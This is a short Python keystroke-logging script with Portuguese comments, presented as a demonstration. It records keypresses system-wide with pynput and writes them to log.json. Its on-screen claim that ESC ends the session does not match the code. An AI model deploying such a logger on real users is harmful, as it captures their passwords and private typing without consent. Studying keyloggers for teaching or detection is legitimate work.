
from pynput import keyboard
import os
import json

os.system("clear")

# Arquivo onde serão armazenadas as teclas da demonstração
arquivo = "log.json"

# Lista de teclas especiais ignoradas
ign = {
    keyboard.Key.alt,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.ctrl,
    keyboard.Key.shift
}

registros = []


def on_press(key):
    try:
        caractere = key.char

        if caractere:
            registros.append(caractere)

    except AttributeError:
        if key not in ign:
            registros.append(str(key))

    with open(arquivo, "w", encoding="utf-8") as op:
        json.dump(registros, op, ensure_ascii=False, indent=4)


def demonstracao():
    print("Demonstração de registro de teclas")
    print("Digite na janela de demonstração.")
    print("Pressione ESC para encerrar.")

    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()


if __name__ == "__main__":
    demonstracao()
